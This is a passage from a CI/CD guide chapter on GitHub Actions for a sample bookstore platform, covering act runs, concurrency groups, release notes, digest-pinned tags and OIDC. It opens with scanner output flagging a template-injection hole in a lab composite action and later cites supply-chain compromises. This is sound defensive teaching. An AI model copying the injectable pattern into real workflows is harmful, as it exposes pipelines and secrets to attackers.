   |       ---              ^^^^^^^^^^^^^^^^^ may expand into attacker-controllable code
# ...
1 findings (1 unsafe fixes): 0 informational, 0 low, 0 medium, 1 high
zizmor exit code: 14
```

zizmor reports `template-injection` and exits with 14, the code for a
high-severity finding. What is new here is where the expression sits: in a
composite action's `run:`, an input is attacker-controllable whenever a caller
passes it something an attacker controls, such as a PR title. The injection
and the `env:` fix run in [Part 18 ch.08, Part
1](../18-devsecops-practice/08-the-pipeline-as-a-target.md#part-1-template-injection-then-the-env-fix).
The real action uses that fix, and lab step 2 is clean.

Lab step 4 runs the caller with act:

```bash
XDG_CACHE_HOME="$work/act-go" act push -W .github/workflows/ci.yml -P ubuntu-latest=-self-hosted --no-cache-server >"$work/act-go.log" 2>&1; echo "act exit code: $?"
grep -E '^\[ci/go\] +(⭐|✅|❌|🏁)|^\[ci/go\] +\| (ok|FAIL|--- FAIL)' "$work/act-go.log" | grep -v -E 'Post |Set up job|Complete job'
```

<!-- gate: output -->
```
act exit code: 0
[ci/go] ⭐ Run Main actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
[ci/go]   ✅  Success - Main actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 [3.951438ms]
[ci/go] ⭐ Run Main The steps every Go service shares, as one step
[ci/go] ⭐ Run Main Set up Go from the module's go.mod
[ci/go]   ✅  Success - Main Set up Go from the module's go.mod [5.461699323s]
[ci/go] ⭐ Run Main go mod download, go vet, go test
[ci/go]   | ok      github.com/bookstore-platform/catalog   1.056s
[ci/go]   ✅  Success - Main go mod download, go vet, go test [45.791495088s]
[ci/go]   ✅  Success - Main The steps every Go service shares, as one step [1m2.55486482s]
[ci/go] 🏁  Job succeeded
```

`$work` is the lab's temporary directory. `-P ubuntu-latest=-self-hosted` is
act's host mode, with no container ([Part 18 ch.08, Part
0](../18-devsecops-practice/08-the-pipeline-as-a-target.md#part-0-the-tools)
explains it). act skipped the real `actions/checkout` and used the working
tree it already had; the step took 15 ms. The action ran as one step, the
outer line that ends at 1m38s, with the two steps of its `runs:` block inside
it, and `go test` printed `ok github.com/bookstore-platform/catalog`. act is
not GitHub: [Part 18
ch.08](../18-devsecops-practice/08-the-pipeline-as-a-target.md#part-0-the-tools)
lists what it leaves out.

This section does not edit the three templates; changing the files the
chapter walks through is the owner's call. As a snippet, this is the
catalog `lint-test` job after the change. The action's default flags have no
coverage, so the call passes the template's own flags, and `coverage.out`
lands in `app/catalog`, the path the upload step reads:

```yaml
    steps:
      # harden-runner, when the job uses it, stays the first step.
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          persist-credentials: false
      - name: Go steps shared by the services
        uses: ./.github/actions/go-ci # zizmor: ignore[self-repository]
        with:
          working-directory: app/catalog
          test-flags: >-
            -short -race -count=1
            -coverpkg=./... -coverprofile=coverage.out
      # golangci-lint and the coverage upload-artifact step stay in the job.
```

This is a trade-off, not a free refactor. The template runs `go vet`, then
`golangci-lint`, then the tests, so a lint failure stops the job before the
slow race-detector run. The action runs `go mod download`, `go vet` and
`go test` in one step, so after the change the tests run before
`golangci-lint`. A team that wants the cheap checks first splits the action
into two, or keeps lint ahead of the call in its own job.

### 5. Concurrency groups and debug logging

[Part 15 ch.01](01-pr-to-production-lifecycle.md) frames the loop that
these runs sit inside. The chapter already sets a concurrency group. The
`concurrency:` line of
the skeleton under Quick Reference and the catalog template at line 105
both put the ref in the group name and set `cancel-in-progress: true`. This
section explains what that key does, and what the lab could and could not
show.

The GitHub docs give these rules for a group:

- At most one run in the group is running at a time.
- By default, at most one run is pending. A newer pending run cancels the
  older pending run. `queue: max` allows up to 100 pending runs, and the
  docs say combining it with `cancel-in-progress: true` is a workflow
  validation error.
- `cancel-in-progress: true` also cancels the running run.
- Group names are case-insensitive.
- The group expression may use the `github`, `inputs`, `vars`, `needs`,
  `strategy` and `matrix` contexts.

The source for these is
[Control workflow concurrency](https://docs.github.com/en/actions/how-tos/write-workflows/choose-when-workflows-run/control-workflow-concurrency).

The group design below is the author's reasoning, not a rule from the docs.
For CI, the group is the ref. A second push to a branch then replaces the
first, so the checks on a PR always describe its latest commit. A deploy is
different. A cancelled build can already have pushed an image without
opening the promotion PR, which leaves a half-finished promotion. So a
deploy group is keyed by what it deploys, the environment or the service,
and `cancel-in-progress` is not set on it unless there is a written reason.
The guide's own example is `.github/workflows/bookstore-release.yml`, lines
91 to 93: `group: bookstore-release-${{ inputs.service }}` with
`cancel-in-progress: false`.

That is not the whole answer. By the docs' rule above, the default queue still
holds one pending run, so a second dispatch for the same service replaces a
first one that is still waiting. The waiting deploy is dropped, while nothing
that is running is cancelled. If every deploy must run, in order, the group
needs `queue: max`; the docs' own deploy example uses it. The production notes
repeat that.

The two CI examples named at the top of this section do not follow that
design on `main`. The catalog template's group is `catalog-ci-${{
github.ref }}` with `cancel-in-progress: true`
(`ci/.github-workflows-catalog.yml`, lines 105 to 108), and the Quick
Reference skeleton has the same key. On a branch that is the CI case above.
On `main` the same workflow also runs `build-sign-push` and
`update-gitops-pr`, so a second push to `main` can cancel a run between the
image push and the promotion PR. Two ways out. One is to cancel only off
`main`: `cancel-in-progress: ${{ github.ref != 'refs/heads/main' }}`. The
other is to tolerate it, on the reasoning that the push is addressed by
digest, the next push repeats the work, and an image with no promotion PR is
an orphan that does no harm. This guide does not edit the templates; which
one to take is the owner's call.

Lab step 5 shows what act does with the same key. The lab's test workflow,
`hold.yml`, has this key:

```bash
grep -A2 '^concurrency:' .github/workflows/hold.yml
```

<!-- gate: output -->
```
concurrency:
  group: hold-${{ github.ref }}
  cancel-in-progress: true
```

The lab then starts two act runs of it, eight seconds apart:

```bash
XDG_CACHE_HOME="$work/hold-a" act push -W .github/workflows/hold.yml -P ubuntu-latest=-self-hosted --no-cache-server >"$work/hold-a.log" 2>&1 &
sleep 8
XDG_CACHE_HOME="$work/hold-b" act push -W .github/workflows/hold.yml -P ubuntu-latest=-self-hosted --no-cache-server >"$work/hold-b.log" 2>&1 &
wait
for r in a b; do echo "run $r:"; grep -E 'finished|Job (succeeded|failed)|cancel' "$work/hold-$r.log" | sed 's/^/  /'; done
```

<!-- gate: output -->
```
run a:
  [hold/hold]   | finished, nothing cancelled this run
  [hold/hold] 🏁  Job succeeded
run b:
  [hold/hold]   | finished, nothing cancelled this run
  [hold/hold] 🏁  Job succeeded
```

Both runs printed `finished, nothing cancelled this run` (a line the
workflow itself prints) and `Job succeeded`. act ignores `concurrency`, as
its [not supported](https://nektosact.com/not_supported.html) page says, so
the group never applies. Only a run on GitHub shows a superseded run
cancelled.

This lab does not record that cancellation. The repository holds a
dispatch-only workflow for it, `.github/workflows/lab-15-02-runner-side.yml`.
GitHub starts a `workflow_dispatch` run only from a file on the default
branch ([events that trigger
workflows](https://docs.github.com/en/actions/reference/workflows-and-actions/events-that-trigger-workflows)),
so the file has to be on `main` first. Then two `gh workflow run
lab-15-02-runner-side.yml --ref main` calls, about 20 seconds apart, put two
runs in one group, and `gh run list --workflow lab-15-02-runner-side.yml
--json databaseId,status,conclusion` should show the first `cancelled` and
the second `success`. That outcome is what the docs say. It is not a
recording, and the first run has not been made.

Step debug logging is described here and was not run. Setting the secret or
variable `ACTIONS_STEP_DEBUG` to `true` turns on step debug logging, and
`ACTIONS_RUNNER_DEBUG` does the same for runner diagnostic logging. The
secret wins over the variable. The
[debug logging](https://docs.github.com/en/actions/how-tos/monitor-workflows/enable-debug-logging)
page says that "anyone who has access to run a workflow can enable runner
diagnostic logging and step debug logging for a workflow re-run". The other
way is a re-run with the "Enable debug logging" checkbox, or `gh run rerun
RUN_ID --debug` from the `gh` CLI. A re-run is allowed up to 30 days after
the first run, and a run allows at most 50 re-runs
([re-run workflows and
jobs](https://docs.github.com/en/actions/how-tos/manage-workflow-runs/re-run-workflows-and-jobs)).

To re-run only what failed, add `--failed`: `gh run rerun RUN_ID --failed
--debug`. `gh run rerun` also takes `-j JOB_ID` for one job, so `gh run
rerun RUN_ID -j JOB_ID --debug` re-runs that job with debug on ([`gh run
rerun`](https://cli.github.com/manual/gh_run_rerun)). The docs say that when
you re-run failed jobs or a specific job, GitHub also re-runs the jobs that
depend on them, and that the "Re-run failed jobs" menu entry has the same
"Enable debug logging" checkbox as "Re-run all jobs". `--failed` needs a run
that has failed jobs. The runner-side workflow succeeds, so for it the
command is `gh run rerun RUN_ID --debug` alone.
The runner-side workflow prints a `::debug::` line in its "Which run is
this" step, which a plain run does not show, and its header comment says
so. That line is what
to look for after `gh run rerun RUN_ID --debug`.

### 6. Release notes and a version tag tied to the digest

Two public conventions tell a tool what a version means. Conventional
Commits 1.0.0 gives the commit subject a shape:
`<type>[scope]: <description>`. A `fix` is a patch change, a `feat` is a
minor change, and a `BREAKING CHANGE:` footer or a `!` after the type is a
major change. The other types, such as `docs`, `chore` and `ci`, do not
change the version by themselves. SemVer 2.0.0 says what the numbers mean.
Major version 0 is initial development, where anything may change. Version
1.0.0 defines the public API. The sources are the
[Conventional Commits 1.0.0](https://www.conventionalcommits.org/en/v1.0.0/)
and [SemVer 2.0.0](https://semver.org/) pages.

Lab step 6 makes notes from a fixture history in a throwaway repository.
The tag `v0.1.0` marks an earlier release, and five commits follow it:

```bash
git log --format='%s' v0.1.0..HEAD
```

<!-- gate: output -->
```
WIP stuff
chore: bump the linter
docs: explain the retry budget
fix(orders): reject a negative quantity
feat(catalog): add the author filter
```

git-cliff reads those subjects with the config in `ci/cliff.toml`, which
the lab copies next to the repository. The config keeps only Conventional
Commits, so `WIP stuff` is not in the notes. Its last parser skips every
type that has no section, so the `chore` commit is not in them either. The
command's `grep` drops git-cliff's INFO and WARN log lines.

```bash
git-cliff --config cliff.toml --unreleased --tag v0.2.0 2>&1 | grep -v -E '^$|INFO|WARN'
```

<!-- gate: output -->
```
# Changelog
## v0.2.0 (2026-12-22)
### Added
- **catalog:** Add the author filter
### Documentation
- Explain the retry budget
### Fixed
- **orders:** Reject a negative quantity
```

The commit dates in the fixture are fixed, but the date in the `## v0.2.0`
heading is the day the lab ran, because git-cliff stamps a `--tag` on
unreleased commits with the current time. A rerun on another day prints
another date. `--unreleased` lists the commits that are not in a release yet,
and `--tag` labels them with a version without creating a tag.
`--bumped-version` prints the next version:

```bash
git-cliff --config cliff.toml --bumped-version 2>/dev/null
```

<!-- gate: output -->
```
v0.2.0
```

The `feat` makes the next version a minor bump, v0.2.0 after v0.1.0.

The lab also ran git-cliff on this repository's own history. Its subjects
start with chapter numbers, such as `00.04: ...`, and only some of them are
conventional:

```bash
# This repository, since its v1.0.0 tag: the subjects are chapter-prefixed, not conventional.
echo "commits since v1.0.0: $(git rev-list --count v1.0.0..HEAD)"
echo "lines in the notes it writes: $(git-cliff --config full-guide/examples/bookstore-platform/ci/cliff.toml --unreleased --tag v1.0.1 2>/dev/null | grep -c '^- ')"
echo "next version it proposes: $(git-cliff --config full-guide/examples/bookstore-platform/ci/cliff.toml --bumped-version 2>/dev/null)"
```

<!-- gate: output -->
```
commits since v1.0.0: 1164
lines in the notes it writes: 16
next version it proposes: v1.0.1
```

At the recording, 1164 commits sat between v1.0.0 and HEAD. Only 16 of them
became lines in the notes, and the next version it proposed was v1.0.1. A
changelog tool needs the convention before it can say anything useful. This
config keeps conventional commits only, so the notes are short and true
rather than long and wrong. These numbers change with every commit; the
transcript is the record of this one. The dry run created no tag, no commit
and no release.

[release-please](https://github.com/googleapis/release-please/blob/main/docs/cli.md)
is the other common tool, and it has `release-pr` and `github-release`
commands. Its CLI needs `--token` and `--repo-url`, its `--dry-run` still
needs the token, and no offline mode is documented, so the lab did not run
it. git-cliff is used here because it needs neither.

Lab step 7 ties a version tag to the digests the release workflow pins. The
prod overlay's `images/kustomization.yaml` (under
`full-guide/examples/bookstore/kustomize/overlays/prod/`) pins the catalog
and orders images by digest. The payments-worker and storefront entries
still carry placeholder tags (`newTag: 1.0.0`), so `pins` finds two digests
and no more. The two shell functions the lab uses are printed with
`declare -f`:

```bash
declare -f pins tag_matches
```

<!-- gate: output -->
```
pins () 
{ 
    awk '/^- digest:/ {d=$3} /^  newName:/ { if (d != "") print "image: " $2 "@" d; d = "" }' "${1:-/dev/stdin}"
}
tag_matches () 
{ 
    local want got;
    [ "$(git cat-file -t "refs/tags/$1" 2> /dev/null)" = tag ] || return 1;
    want=$(git for-each-ref "refs/tags/$1" --format='%(contents)' | grep '^image: ' | sort);
    got=$(git show "$1^{commit}:images/kustomization.yaml" | pins | sort);
    [ -n "$want" ] && [ "$want" = "$got" ]
}
```

`pins` prints one `image:` line per digest pin. `tag_matches` checks three
things: the tag is an annotated tag object, the tag message names at least
one image, and the `image:` lines in the message equal the pins in the pin
file at the tagged commit. In the lab, `images/kustomization.yaml` is a copy
of the prod pin file inside the throwaway repository. These are its pins,
cut to 12 digest characters:

```bash
pins images/kustomization.yaml | sed 's/@sha256:\(.\{12\}\).*/@sha256:\1.../'
```

<!-- gate: output -->
```
image: ghcr.io/abd-ulbasit/bookstore-catalog@sha256:eaa26ada0a2e...
image: ghcr.io/abd-ulbasit/bookstore-orders@sha256:78ad1a65b964...
```

The lab writes an annotated tag whose message holds those lines, and reads
the tag back:

```bash
{ echo "bookstore v0.2.0"; echo; pins images/kustomization.yaml; } > "$work/tag-message.txt"
git tag -a v0.2.0 -F "$work/tag-message.txt"
git cat-file -t v0.2.0
git for-each-ref refs/tags/v0.2.0 --format='%(contents)' | sed 's/@sha256:\(.\{12\}\).*/@sha256:\1.../'
```

<!-- gate: output -->
```
tag
bookstore v0.2.0

image: ghcr.io/abd-ulbasit/bookstore-catalog@sha256:eaa26ada0a2e...
image: ghcr.io/abd-ulbasit/bookstore-orders@sha256:78ad1a65b964...
```

The first line, `tag`, is the object type: an annotated tag, not a
lightweight one. `git tag -a` makes that object, and the
[git-tag manual](https://git-scm.com/docs/git-tag) says annotated tags are
meant for release. A tag that records digests says what was released. It does
not say that your pipeline built the image behind each digest; that is the
signature and provenance check of [Part 15
ch.03](03-image-signing-and-provenance.md). Here the tag check passes:

```bash
tag_matches v0.2.0 && echo "v0.2.0: the tag records exactly the digests the pin file holds" || echo "v0.2.0: MISMATCH"
```

<!-- gate: output -->
```
v0.2.0: the tag records exactly the digests the pin file holds
```

Then the lab writes a tag by hand, with a digest of all zeros that the pin
file does not hold. The function refuses it. That refusal is deliberate:

```bash
{ echo "bookstore v0.2.1"; echo; echo "image: ghcr.io/abd-ulbasit/bookstore-catalog@sha256:0000000000000000000000000000000000000000000000000000000000000000"; } > "$work/tag-wrong.txt"
git tag -a v0.2.1 -F "$work/tag-wrong.txt"
tag_matches v0.2.1 && echo "v0.2.1: ok" || echo "v0.2.1: REFUSED, the tag names a digest the pin file does not hold"
```

<!-- gate: output -->
```
v0.2.1: REFUSED, the tag names a digest the pin file does not hold
```

Last, the lab adds one more commit, `feat(payments)!: drop the v1
callback`, and asks git-cliff for the next version. The `!` makes the
change a breaking one:

```bash
git-cliff --config cliff.toml --bumped-version 2>/dev/null
```

<!-- gate: output -->
```
v1.0.0
```

The next version is v1.0.0, a major bump. This config has no `[bump]` table,
so a breaking commit on 0.2.0 crosses from 0 to 1. SemVer says 1.0.0 defines
the public API, so crossing to it should be a decision, not a side effect of
one commit. A team that is not ready sets `breaking_always_bump_major = false`
under `[bump]`; git-cliff's [bump
configuration](https://git-cliff.org/docs/configuration/bump) says a breaking
change then bumps the minor version while the major is 0, and
`features_always_bump_minor = false` makes a feature bump the patch. Run
outside the lab, with `breaking_always_bump_major = false` the fixture's
breaking commit gives v0.3.0. With `features_always_bump_minor = false`, a
plain `feat:` commit after v0.2.0 (the fixture has none) gives v0.2.1. Neither
result is in the recording. `ci/cliff.toml` carries the table as a comment.
All of the tags above live in the throwaway repository. The lab's own check
shows that the guide repository has no `v0.2.0` tag, and it never ran `gh
release`.

The author's reasoning, not from the docs: the tag belongs on the commit
that merges the promotion PR
([Part 15 ch.04](04-multi-environment-promotion.md)), and never on a commit
on a branch. Then the digests in the tag are the ones that were promoted.

To publish, `gh release create` can use `--verify-tag`, which stops if the
tag is not already on the remote, and `--notes-from-tag`, which takes the
notes from the tag annotation. Immutable releases lock a tag to its commit
and protect the assets. Both are described in the
[gh release create](https://cli.github.com/manual/gh_release_create) manual
and the
[immutable releases](https://docs.github.com/en/code-security/concepts/supply-chain-security/immutable-releases)
page. The lab did not run them.

## How it works under the hood

- **OIDC trust between GitHub and AWS.** The
  `aws-actions/configure-aws-credentials` step works because of a
  trust relationship configured *once* in AWS (Part 14 ch.07's territory):
  an IAM OIDC identity provider points at
  `token.actions.githubusercontent.com`, and an IAM role
  (`github-actions-ecr-catalog`) has a trust policy that admits a GitHub
  Actions JWT only when the `sub` claim names the environment, the `ref` is
  `main` and the audience is STS:

  ```json
  "Condition": {
    "StringEquals": {
      "token.actions.githubusercontent.com:aud": "sts.amazonaws.com",
      "token.actions.githubusercontent.com:sub": "repo:GITHUB_ORG/bookstore:environment:bookstore-publish",
      "token.actions.githubusercontent.com:ref": "refs/heads/main"
    }
  }
  ```

  A job that names an environment gets a `sub` with the environment in it
  and no branch, so a trust policy that still matches
  `repo:GITHUB_ORG/bookstore:ref:refs/heads/main` never matches the publish
  job. The `ref` condition and the environment's deployment rule are two
  checks on the branch. The [GitHub OIDC reference](https://docs.github.com/en/actions/deployment/security-hardening-your-deployments/about-security-hardening-with-openid-connect)
  lists the claims. When the workflow runs:
  1. GitHub mints a short-lived JWT signed by their key (the
     `id-token: write` permission unlocks this).
  2. The action exchanges the JWT at STS for role credentials.
  3. The credentials expire when the role session ends, whether the workflow
     finishes or not. The action defaults to one hour (`role-duration-seconds`
     accepts 15 minutes to 12 hours). A leak is bounded in time.
  No `AWS_ACCESS_KEY_ID` is ever in a GitHub secret. The whole pattern
  ports to GCP Workload Identity Federation and Azure OIDC Federation
  with one-line action changes; the model is identical.

- **The buildx cache and the Go cache are different things.** The Go
  cache (module + build cache) is keyed by `go.sum` via
  `actions/setup-go`'s `cache: true`. A cache *hit* skips
  `go mod download` and reuses compiled packages (saves 30s+ per run).
  The Buildx cache (`cache-from: type=gha`) is keyed by job-scope
  (`scope: catalog`) and reuses Docker *layers* across runs: a cache
  hit means the multi-stage build's `go build` step doesn't re-run, and
  the `COPY --from=builder` only re-emits changed layers. Both caches
  are capped at GitHub's default of 10 GB per repository, and an entry not
  read for seven days is removed. A miss only makes the build slower; the
  workflow still passes.

- **Service containers are real containers on the runner, not in-
  process mocks.** `services: postgres:` brings up the postgres image as
  a real Docker container on the GitHub-hosted runner before the job's
  steps execute; the runner's network namespace makes
  `localhost:5432` route to it. The `health-cmd` makes the runner *wait*
  for `pg_isready` before running the first step (without it, the first
  test races the container startup and can fail on a cold runner). Service
  containers don't persist between jobs; each job
  brings up its own.

- **`docker/build-push-action` outputs the digest because the registry
  computes it on push.** A push uploads layer blobs + a manifest; the
  registry hashes the *manifest* and returns
  `sha256:HASH`. The action exposes this as
  `steps.build.outputs.digest`. The digest is **content-addressable**:
  if the bytes change, the digest changes; if the digest is stable, the
  bytes are stable. cosign signs *the string* `sha256:HASH`; kubelet
  pulling `<IMAGE>@sha256:HASH` re-hashes the pulled bytes and refuses
  to start the container if they don't match. This is the property that
  makes pinning by digest *mean* something. A tag is just a pointer
  that anyone with push access can move.

- **`peter-evans/create-pull-request` reuses an existing PR if the
  branch already exists.** The action computes a branch name
  (`bump/catalog-<SHA>`); if a PR on that branch is already open, it
  pushes new commits to it instead of opening a duplicate. This matters
  when CI re-runs (e.g. someone re-runs the workflow after a flaky
  scan): the second run updates the existing PR rather than spawning
  N duplicates that humans then have to close. **Idempotency by
  branch-name** is the implementation detail; without it, the PR
  queue would be unusable at scale.

- **Branch protection rules on the GitOps repo are the security
  boundary for environment promotion.** The workflow opens PRs; the
  GitOps repo's branch protection decides who can merge them. Standard
  pattern:
    - dev overlay PRs: auto-merge enabled, no required reviewers.
    - staging overlay PRs: one required reviewer (the team owning the
      service).
    - prod overlay PRs: two required reviewers (the team + a platform
      engineer).
  This workflow opens only the dev PR. Staging and prod are promotion PRs
  that move the same digest with no rebuild ([15.04](04-multi-environment-promotion.md)).
  Nothing automated checks the staging soak yet; 15.04 explains the gap.

- **The path filter is a runner-minutes optimisation, not a security
  boundary.** `paths: ['app/catalog/**']` makes the catalog workflow
  *skip* when only `app/orders/` changes. It is a cost optimisation
  (GitHub-hosted runner minutes are not free) and a focus optimisation
  (PR reviewers only see relevant CI noise). It is **not** a security
  boundary: a malicious PR can be crafted to match any path filter,
  and changes to the workflow file itself bypass it. The security
  boundary remains the `if: github.event_name == 'push' && ref ==
  refs/heads/main` guard on secret-needing jobs.

- **Pin every action to a commit SHA.** A tag is a pointer its owner can
  move. In 2025, versions of `tj-actions/changed-files` through 45.0.7 let
  remote attackers read secrets from workflow logs (CVE-2025-30066,
  [GHSA-mrrh-fwg8-r2c3](https://github.com/advisories/GHSA-mrrh-fwg8-r2c3)).
  In March 2026, 76 of the 77 version tags of `aquasecurity/trivy-action`
  were force-pushed to malicious commits
  ([GHSA-69fq-xp46-6x23](https://github.com/advisories/GHSA-69fq-xp46-6x23),
  CVE-2026-33634). A SHA names the code that runs, so the code that runs is
  the code you reviewed. Dependabot can propose SHA bumps as reviewable pull
  requests, with the release named in the comment.
- **Scope secrets to environments.** The publish jobs here use the
  `bookstore-publish` environment, with a required reviewer, a deployment
  rule that allows `main` only, and the role ARN and the GitOps token inside
  it, so a development workflow never sees them. The Terraform apply workflow in
  [14.07](../14-eks-in-production-a-to-z/07-infrastructure-cicd-and-drift.md)
  uses the same pattern.
- **Run publish jobs on runners you control, when the risk warrants it.**
  The publish job holds the OIDC session and the GitOps token while it runs.
  Self-hosted runners in a controlled network narrow who can reach that
  memory. The cost is a runner pool to operate.
- **Review the workflow file like code.** A change to `.github/workflows/`
  decides what every other change can do. Give that path a CODEOWNERS entry
  for the platform team, with the same review as application code.

## Production notes

> **In production: keep a composite action small, pinned and secret-free.**
> A composite action runs with whatever permissions the caller's job has, so
> every step it adds widens every caller. Pin each action it uses by commit
> SHA, as the templates do, and keep secrets in the caller.

> **In production: do not set `cancel-in-progress: true` on a group that
> deploys without writing down why.** A cancelled deploy can stop halfway
> through a promotion. Put the reason in the workflow file, next to the key.
> `cancel-in-progress: false` alone still drops a waiting deploy: the
> default queue keeps one pending run and replaces an older pending one.
> Use `queue: max` when every deploy must run, in order. It cannot be
> combined with `cancel-in-progress: true`. `bookstore-release.yml` shows
> the group; it does not set `queue`.

> **In production: alert on workflow *infrastructure* failures, not just
> test failures.** A workflow that fails at "Configure AWS credentials" has
> an infrastructure problem: the OIDC provider drifted, the role's trust
> policy changed, or the IAM permissions were tightened. Send the failure
> webhook to PagerDuty ([15.10](10-incident-response-and-on-call.md)) so a
> sustained credentials failure pages the platform team, while a failed test
> notifies the service team.

> **In production: keep PR runs short and main runs strict.** PR runs must
> finish before a developer switches away, so lint, unit and scan run on
> every PR. Main runs can be slower because they happen on merge. If the
> integration suite outgrows the PR budget, move its heavy part to a
> scheduled `nightly` workflow.

## Cited, not run

The lab did not run these. Each claim here is cited and not shown.

- **The two runner-side dispatches.** The first run being cancelled by its
  concurrency group is not recorded. The workflow
  `.github/workflows/lab-15-02-runner-side.yml` is dispatch-only, and GitHub
  starts a `workflow_dispatch` run only from a file on the default branch,
  so it has to be merged there before it can be dispatched. Section 5 says
  what to run. The sources are [control workflow
  concurrency](https://docs.github.com/en/actions/how-tos/write-workflows/choose-when-workflows-run/control-workflow-concurrency)
  and [events that trigger
  workflows](https://docs.github.com/en/actions/reference/workflows-and-actions/events-that-trigger-workflows).
- **`gh run rerun RUN_ID --debug`, `--failed` and step debug logging.** They
  need the runner-side workflow on the default branch too. The sources are
  [re-run workflows and
  jobs](https://docs.github.com/en/actions/how-tos/manage-workflow-runs/re-run-workflows-and-jobs)
  and [enable debug
  logging](https://docs.github.com/en/actions/how-tos/monitor-workflows/enable-debug-logging).
- **A release-please dry run.** Its CLI needs `--token` and `--repo-url` and
  documents no offline mode, so the chapter cites it and does not run it.
  The source is the [release-please CLI
  page](https://github.com/googleapis/release-please/blob/main/docs/cli.md).
- **`gh release create` and immutable releases.** They are described only.
  Nothing tags or releases the guide repository. The sources are the [`gh
  release create` manual](https://cli.github.com/manual/gh_release_create)
  and the [immutable releases
  page](https://docs.github.com/en/code-security/concepts/supply-chain-security/immutable-releases).
- **The `uses: $/path` form of a local action.** This repository keeps `./`
  with a zizmor ignore, because actionlint 1.7.12 rejects `$/`. The
  recommendation, and that it is not available on GitHub Enterprise Server,
  come from [find and customize
  actions](https://docs.github.com/en/actions/how-tos/write-workflows/choose-what-workflows-do/find-and-customize-actions).
  The runner version, 2.336.0 or newer, comes from the [changelog
  post](https://github.blog/changelog/2026-07-01-reference-same-repository-actions-with-self-repository-syntax/).
- **act in Docker-container mode, and `harden-runner` under act.** The lab
  uses host mode because the medium image act pulls by default,
  `catthehacker/ubuntu:act-latest` (the same image as `act-26.04` when
  checked on 2026-12-22), is about 560 MiB compressed for amd64 on Docker
  Hub, and the chapter claims nothing about either mode beyond that.
  The act default is on its [runners
  page](https://nektosact.com/usage/runners.html). act's limits are on its [not
  supported](https://nektosact.com/not_supported.html) page.
- **`docker stats` for node containers.** There is no cluster and no
  container, so the footprint step prints disk use, `/proc/pressure/memory`
  and `free -m` instead. No etcd fsync or registry-cache notes apply.

## Quick Reference

```sh
# Inspect the catalog workflow (the canonical pipeline of this Part):
cat examples/bookstore-platform/ci/.github-workflows-catalog.yml

# Run the locally-reproducible stages (no OIDC, no ECR):
( cd examples/bookstore-platform/app/catalog && \
    go mod download && go vet ./... && \
    go test -short -race -count=1 -coverpkg=./... ./... )
trivy fs --severity HIGH,CRITICAL --exit-code 1 --ignore-unfixed \
  examples/bookstore-platform/app/catalog

# The Postgres contract test (needs Docker for testcontainers):
( cd examples/bookstore-platform/app/catalog && \
    go test -race -count=1 -run TestPostgresRepo_Contract ./... )

# View the workflow runs (when CI is wired):
gh -R GITHUB_ORG/bookstore run list --workflow catalog.yml
gh -R GITHUB_ORG/bookstore run view  WORKFLOW_RUN_ID --log

# Inspect the GitOps PRs the workflow opens:
gh -R GITHUB_ORG/bookstore-gitops pr list --search 'bump:'
gh -R GITHUB_ORG/bookstore-gitops pr view  PR_NUM

# Verify a published signature. Never sign from a laptop (15.03). Name the identity you expect:
cosign verify \
  --certificate-identity 'https://github.com/GITHUB_ORG/bookstore/.github/workflows/catalog.yml@refs/heads/main' \
  --certificate-oidc-issuer https://token.actions.githubusercontent.com \
  'AWS_ACCOUNT_ID.dkr.ecr.AWS_REGION.amazonaws.com/bookstore/catalog@sha256:DIGEST-HEX'

# act, host mode, runs the caller of the composite action (lab step 4):
act push -W .github/workflows/ci.yml -P ubuntu-latest=-self-hosted --no-cache-server

# zizmor, offline, on a workflow and a composite action (lab step 2):
zizmor --offline --no-progress --color never --format plain \
  .github/workflows/ci.yml .github/actions/go-ci/action.yml 2>&1 | grep -v '^ INFO'

# git-cliff: notes for the next version with no tag created, then the next
# version itself (lab step 6; the config is ci/cliff.toml):
git-cliff --config cliff.toml --unreleased --tag v0.2.0 2>&1 | grep -v -E '^$|INFO|WARN'
git-cliff --config cliff.toml --bumped-version 2>/dev/null

# The annotation of a tag, with the digests it records (lab step 7):
git for-each-ref refs/tags/v0.2.0 --format='%(contents)' | sed 's/@sha256:\(.\{12\}\).*/@sha256:\1.../'

# Not run, from the runner-side workflow's header: dispatch it twice from
# main to see the first run cancelled, then re-run a finished run with step
# debug logging on:
gh workflow run lab-15-02-runner-side.yml --ref main
gh run list --workflow lab-15-02-runner-side.yml --limit 2 --json databaseId,status,conclusion
gh run rerun RUN_ID --debug

# Not run: re-run only the failed jobs of a failed run, or one job, with
# debug on. The jobs that depend on them re-run too:
gh run rerun RUN_ID --failed --debug
gh run rerun RUN_ID -j JOB_ID --debug
```

Minimal workflow skeleton (the shape; full file in
[`examples/bookstore-platform/ci/`](../examples/bookstore-platform/ci/)).
Every action is pinned, and each job asks for only the scopes it needs:

```yaml
name: <SERVICE>-ci
on:
  pull_request: { paths: ['app/<SERVICE>/**'] }
  push:         { branches: [main], paths: ['app/<SERVICE>/**'] }
permissions: { contents: read }            # read-only; jobs ask for more
concurrency:  { group: <SERVICE>-ci-${{ github.ref }}, cancel-in-progress: true }
jobs:
  lint-test:                               # stage 3a: fast gate
    runs-on: ubuntu-latest
    permissions: { contents: read }
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
      - uses: actions/setup-go@b7ad1dad31e06c5925ef5d2fc7ad053ef454303e # v7.0.0
        with: { go-version-file: app/<SERVICE>/go.mod, cache: true, cache-dependency-path: app/<SERVICE>/go.sum }
      - run: go vet ./... && go test -short -race -count=1 ./...
  integration-test:                        # stage 3b: Postgres via testcontainers
    runs-on: ubuntu-latest
    needs: lint-test
    permissions: { contents: read }
    steps: [ { run: go test -race -count=1 -run TestPostgresRepo_Contract ./... } ]
  scan:                                    # stage 3c: Trivy gate (exit-code 1)
    runs-on: ubuntu-latest
    needs: integration-test
    permissions: { contents: read }
    steps:
      - uses: aquasecurity/trivy-action@ed142fd0673e97e23eac54620cfb913e5ce36c25 # v0.36.0
        with: { version: 'v0.76.1', scan-type: fs, scan-ref: app/<SERVICE>, severity: 'HIGH,CRITICAL', exit-code: '1' }
  build-sign-push:                         # stage 4: push to main only; OIDC + cosign
    runs-on: ubuntu-latest
    needs: scan
    if: github.event_name == 'push' && github.ref == 'refs/heads/main'
    environment: bookstore-publish         # reviewer, main only, holds the role ARN
    permissions: { contents: read, id-token: write, attestations: write }
    steps:
      - uses: aws-actions/configure-aws-credentials@7474bc4690e29a8392af63c5b98e7449536d5c3a # v4.3.1
